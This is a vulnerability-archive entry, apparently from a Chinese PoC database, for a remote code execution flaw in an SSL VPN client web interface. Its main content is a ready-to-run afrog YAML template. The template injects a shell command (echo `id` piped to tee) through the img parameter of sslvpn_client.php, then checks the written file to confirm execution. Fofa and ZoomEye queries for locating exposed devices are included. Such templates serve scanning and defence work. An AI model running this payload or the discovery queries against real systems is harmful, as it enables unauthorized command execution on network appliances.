---
title: 'sslvpn-client-rce: SSL VPN Client RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: sslvpn-client
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sslvpn-client-rce.yaml
biupoc_url: https://poc.biu.life/ti/rUgDF0hJQN8c3MtQaAKuWIvtB16DNeHYk-N03ZS9gUBvn3zaiFto-CB3n6MST3tSd1cMckGObG1aNw
references:
- https://stack.chaitin.com/poc/detail/4755
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sslvpn-client-rce.yaml
- https://s4e.io/tools/ssl-vpn-client-remote-code-execution
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
---

# sslvpn-client-rce: SSL VPN Client RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rUgDF0hJQN8c3MtQaAKuWIvtB16DNeHYk-N03ZS9gUBvn3zaiFto-CB3n6MST3tSd1cMckGObG1aNw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sslvpn-client
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: body="/webui/images/default/default/alert_close.jpg"ZoomEye: "/webui/images/default/default/alert_close.jpg"

## PoC

```yaml
id: sslvpn-client-rce

info:
  name: SSL VPN Client RCE
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Fofa: body="/webui/images/default/default/alert_close.jpg"
    ZoomEye: "/webui/images/default/default/alert_close.jpg"
  tags: sslvpn,rce
  created: 2023/12/06

set:
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: GET
      path: /sslvpn/sslvpn_client.php?client=logoImg&img=%20/tmp|echo%20%60id%60%20|tee%20/usr/local/webui/sslvpn/{{randstr}}.txt
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /sslvpn/{{randstr}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_sslvpn-client-rce-ssl-vpn-client-rce.yaml`](../../pocs/2025/2025_sslvpn-client-rce-ssl-vpn-client-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sslvpn-client-rce.yaml
- https://stack.chaitin.com/poc/detail/4755
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sslvpn-client-rce.yaml
- https://s4e.io/tools/ssl-vpn-client-remote-code-execution
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
